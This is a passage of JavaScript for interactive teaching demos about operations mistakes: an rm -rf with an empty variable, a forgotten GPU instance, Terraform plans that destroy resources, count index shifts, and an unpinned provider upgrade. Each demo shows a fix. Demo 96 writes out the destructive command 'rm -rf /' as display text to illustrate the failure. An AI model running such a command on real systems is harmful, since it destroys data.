  /* 96. rm -rf with an empty variable. */
  stepper(
    "rmrf",
    [
      { status: "cleanup.sh", hint: "it cleans the build folder", next: "Run with BUILD_DIR unset" },
      { status: 'rm -rf ""/', hint: "$BUILD_DIR was empty", next: "Ctrl+C! Ctrl+C!" },
      { status: "/usr: gone. /etc: gone.", hint: "luckily, it was a container", next: "Add set -u and :?" },
      { status: "BUILD_DIR: parameter not set", hint: "the script stops, not the server", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "rmrf", "cmd", ['$ rm -rf "$BUILD_DIR"/', "$ rm -rf /", "$ rm -rf /", '$ rm -rf "${BUILD_DIR:?}"/'][step]);
      put(el, "rmrf", "out", [
        "cleaning the build folder…",
        "removing /bin… /boot… /etc…",
        "rm: cannot remove '/proc': busy",
        "BUILD_DIR: parameter null or not set",
      ][step]);
    },
  );

  /* 97. p4d.24xlarge over the weekend. */
  stepper(
    "gpu",
    [
      { status: "instance type: t3.medium", hint: "testing a model for an afternoon", next: "Pick a bigger one" },
      { status: "instance type: p4d.24xlarge", hint: "8 GPUs. just for a minute.", next: "Go home for the weekend" },
      { status: "running since Friday: 64 hours", hint: "an idle GPU is still a billed GPU", next: "Add auto-stop" },
      { status: "idle 30 min, then stopped", hint: "and a budget alert at $100", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      put(el, "gpu", "sel", step ? "p4d.24xlarge" : "t3.medium");
      put(el, "gpu", "cost", ["$0.04", "$32.77", "$2,097", "$16"][step]);
      put(el, "gpu", "per", ["per hour", "per hour", "this weekend", "with auto-stop"][step]);
    },
  );

  /* 98. 1 to add, 47 to destroy. */
  stepper(
    "tfplan",
    [
      { line: "", status: "terraform plan", hint: "renaming one resource", next: "Read the plan" },
      { line: "Plan: 1 to add, 0 to change, 47 to destroy.", status: "47 to destroy", hint: "a rename is a delete plus a create", next: "Type yes without reading" },
      { line: "Destroy complete! Resources: 47 destroyed.", status: "47 resources destroyed", hint: "the plan was right there", next: "Restore, add a moved block" },
      { line: "Plan: 0 to add, 0 to change, 0 to destroy.", status: "moved block: nothing destroyed", hint: "now a rename is just a rename", next: "Reset" },
    ],
    "[data-tfplan-line]",
    (el, step) => {
      put(el, "tfplan", "a", ["Refreshing state…", "+ aws_s3_bucket.logs_archive", "+ aws_s3_bucket.logs_archive", "moved: logs → logs_archive"][step]);
      put(el, "tfplan", "b", ["", "- aws_s3_bucket.logs  (and 46 more)", "- aws_s3_bucket.logs  (and 46 more)", ""][step]);
      put(el, "tfplan", "big", ["", "−47", "−47", "0"][step]);
    },
  );

  /* 99. count shifts the index. */
  stepper(
    "tfcount",
    [
      { status: "3 users: ana, ben, cy", hint: "count = length(var.users)", next: "Remove ben" },
      { status: "plan: 1 to change, 1 to destroy", hint: "you removed ben. terraform renamed him cy.", next: "Look closer" },
      { status: "cy's account: destroyed", hint: "count tracks position, not identity", next: "Switch to for_each" },
      { status: "for_each: only ben is removed", hint: "keyed by name, not by index", next: "Reset" },
    ],
    undefined,
    (el, step) => {
      const keys = step === 3 ? ['["ana"]', '["ben"]', '["cy"]'] : ["[0]", "[1]", "[2]"];
      const names = step === 1 || step === 2 ? ["ana", "ben → cy", "cy"] : ["ana", "ben", "cy"];
      keys.forEach((k, i) => put(el, "tfcount", `k${i}`, k));
      names.forEach((n, i) => put(el, "tfcount", `n${i}`, n));
      put(el, "tfcount", "code", step === 3 ? "for_each = toset(var.users)" : "count = length(var.users)");
    },
  );

  /* 100. The provider upgrade. */
  stepper(
    "tfprov",
    [
      { line: 'version = ">= 4.0"', status: "terraform init -upgrade", hint: "just getting the latest fixes", next: "Run init" },
      { line: 'version = ">= 4.0"', status: "installed hashicorp/aws v5.0.0", hint: "a major version, while you weren't looking", next: "terraform plan" },
      { line: 'version = ">= 4.0"', status: "Error: Unsupported argument", hint: "the S3 bucket resource changed shape", next: 'Pin it: "~> 4.67"' },
      { line: 'version = "~> 4.67"', status: "plan: no changes", hint: "pin it. upgrade on purpose.", next: "Reset" },
    ],
    "[data-tfprov-line]",
    (el, step) => put(el, "tfprov", "ver", step === 1 || step === 2 ? "5.0.0" : "4.67"),
  );
}
